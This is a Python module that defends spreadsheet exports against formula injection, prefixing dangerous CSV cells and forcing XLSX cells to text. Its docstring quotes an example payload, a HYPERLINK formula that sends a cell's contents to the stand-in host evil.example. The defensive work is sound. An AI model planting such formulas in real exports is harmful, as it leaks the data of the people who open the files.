"""Making exported spreadsheets safe to open. (P5.1)

**Formula injection.** A cell that begins with `=`, `+`, `-` or `@` is read by
Excel, LibreOffice and Google Sheets as a formula, and a formula can pull data
out of the sheet to a URL, launch a program through DDE, or just lie. The text
in an export is not ours: supplier names, line descriptions and invoice numbers
come out of documents that anybody can upload, and since the inbox shipped,
documents anybody on an allow-list can email in. A vendor named
`=HYPERLINK("http://evil.example/?x="&A1,"click")` was being written into the
existing CSV and XLSX exports verbatim - and openpyxl turns any string that
starts with `=` into a real formula cell.

Two rules, because the two formats fail differently:

* **CSV**: prefix a single quote. That is the standard defence; every
  spreadsheet shows the quote as a literal and does not evaluate what follows.
* **XLSX**: keep the text exactly as extracted and force the cell's TYPE to
  string. There is no quote to show, and the original characters survive.

What is NOT touched: anything that is not a string (numbers, `Decimal`s, dates
and `None` pass straight through), and strings that are plain numbers. A
negative amount that happens to be held as the text `-12.50` is not an attack
and prefixing it would corrupt every figure in the file.
"""
import re

# Characters that make a spreadsheet read a cell as a formula, or a tab/CR that
# some importers treat as a new cell or row.
_TRIGGERS = ("=", "@", "+", "-", "\t", "\r")

# A plain number, with an optional sign and thousands separators. Deliberately
# strict: `-2+3` and `+1+1` must NOT match.
_PLAIN_NUMBER = re.compile(r"^[+-]?(\d{1,3}(,\d{3})+|\d+)(\.\d+)?([eE][+-]?\d+)?$|^[+-]?\.\d+$")


def is_dangerous(value) -> bool:
    """Would a spreadsheet read this cell as something other than text?"""
    if not isinstance(value, str) or not value:
        return False
    # Leading spaces are skipped by some importers, so " =1+1" is as dangerous
    # as "=1+1".
    probe = value.lstrip(" ")
    if not probe or probe[0] not in _TRIGGERS:
        return False
    # A signed plain number is a number, not an attack.
    return not (probe[0] in "+-" and _PLAIN_NUMBER.match(probe))


def csv_cell(value):
    """The value to write into a CSV cell."""
    if is_dangerous(value):
        return "'" + value
    return value


def csv_row(values) -> list:
    return ["" if v is None else csv_cell(v) for v in values]


def xlsx_cell(ws, row: int, column: int, value):
    """Write one cell, as text when it could be read as a formula."""
    cell = ws.cell(row=row, column=column, value="" if value is None else value)
    if isinstance(value, str) and is_dangerous(value):
        cell.data_type = "s"
    return cell
